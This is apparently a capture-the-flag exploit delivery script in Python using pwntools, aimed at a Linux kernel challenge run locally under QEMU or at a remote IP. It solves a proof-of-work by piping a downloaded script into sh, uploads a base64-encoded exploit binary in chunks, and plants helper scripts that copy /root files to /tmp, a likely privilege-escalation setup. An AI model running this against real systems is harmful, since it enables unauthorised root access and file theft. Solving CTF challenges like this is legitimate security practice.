#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re
import sys

LOCAL = len(sys.argv) > 1 and sys.argv[1] == 'local'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    if LOCAL:
        context.log_level = 'info'
        io = process(['qemu-system-x86_64',
            '-m', '128M', '-smp', '1', '-cpu', 'qemu64,+smep,+smap',
            '-kernel', 'bzImage', '-initrd', 'initramfs.cpio.gz',
            '-nographic', '-monitor', '/dev/null', '-no-reboot',
            '-append', 'console=ttyS0 quiet kaslr panic=0 oops=panic'
        ])
        print("[*] Booting...")
        io.recvuntil(b"buildroot login:", timeout=60)
    else:
        io = remote(HOST, PORT)
        data_recv = io.recvuntil(b"solution:", timeout=60).decode()
        sol = solve_pow(data_recv)
        if not sol:
            print("[-] PoW fail")
            return
        io.sendline(sol.encode())
        print("[*] Waiting boot...")
        io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    print("[*] Creating helper scripts...")
    io.sendline(b"echo '#!/bin/sh' > /tmp/x")
    time.sleep(0.1)
    io.sendline(b"echo 'cat /root/* > /tmp/f' >> /tmp/x")
    time.sleep(0.1)
    io.sendline(b"chmod +x /tmp/x")
    time.sleep(0.1)
    io.sendline(b"printf '\\xff\\xff\\xff\\xff' > /tmp/p")
    time.sleep(0.1)
    io.sendline(b"chmod +x /tmp/p")
    time.sleep(0.1)

    print("[*] Uploading exploit...")
    io.sendline(b"rm -f /tmp/e.b64 /tmp/e")
    time.sleep(0.1)

    # Upload in chunks using printf
    chunk_size = 500
    chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]

    for i, chunk in enumerate(chunks):
        cmd = f"printf '%s' '{chunk}'>>/tmp/e.b64"
        io.sendline(cmd.encode())
        time.sleep(0.02)
        if i % 10 == 0:
            print(f"[*] {i}/{len(chunks)}")
            try: io.recv(timeout=0.1)
            except: pass

    time.sleep(1)

    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e && echo READY")
    time.sleep(1)
    try:
        out = io.recvuntil(b"READY", timeout=5)
        print(out.decode(errors='ignore'))
    except Exception as e:
        print(f"Warning: {e}")

    io.sendline(b"ls -la /tmp/e; file /tmp/e")
    time.sleep(0.5)
    try:
        out = io.recv(timeout=2)
        print(out.decode(errors='ignore'))
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

    # Wait for output
    time.sleep(3)

    io.interactive()

if __name__ == "__main__":
    main()
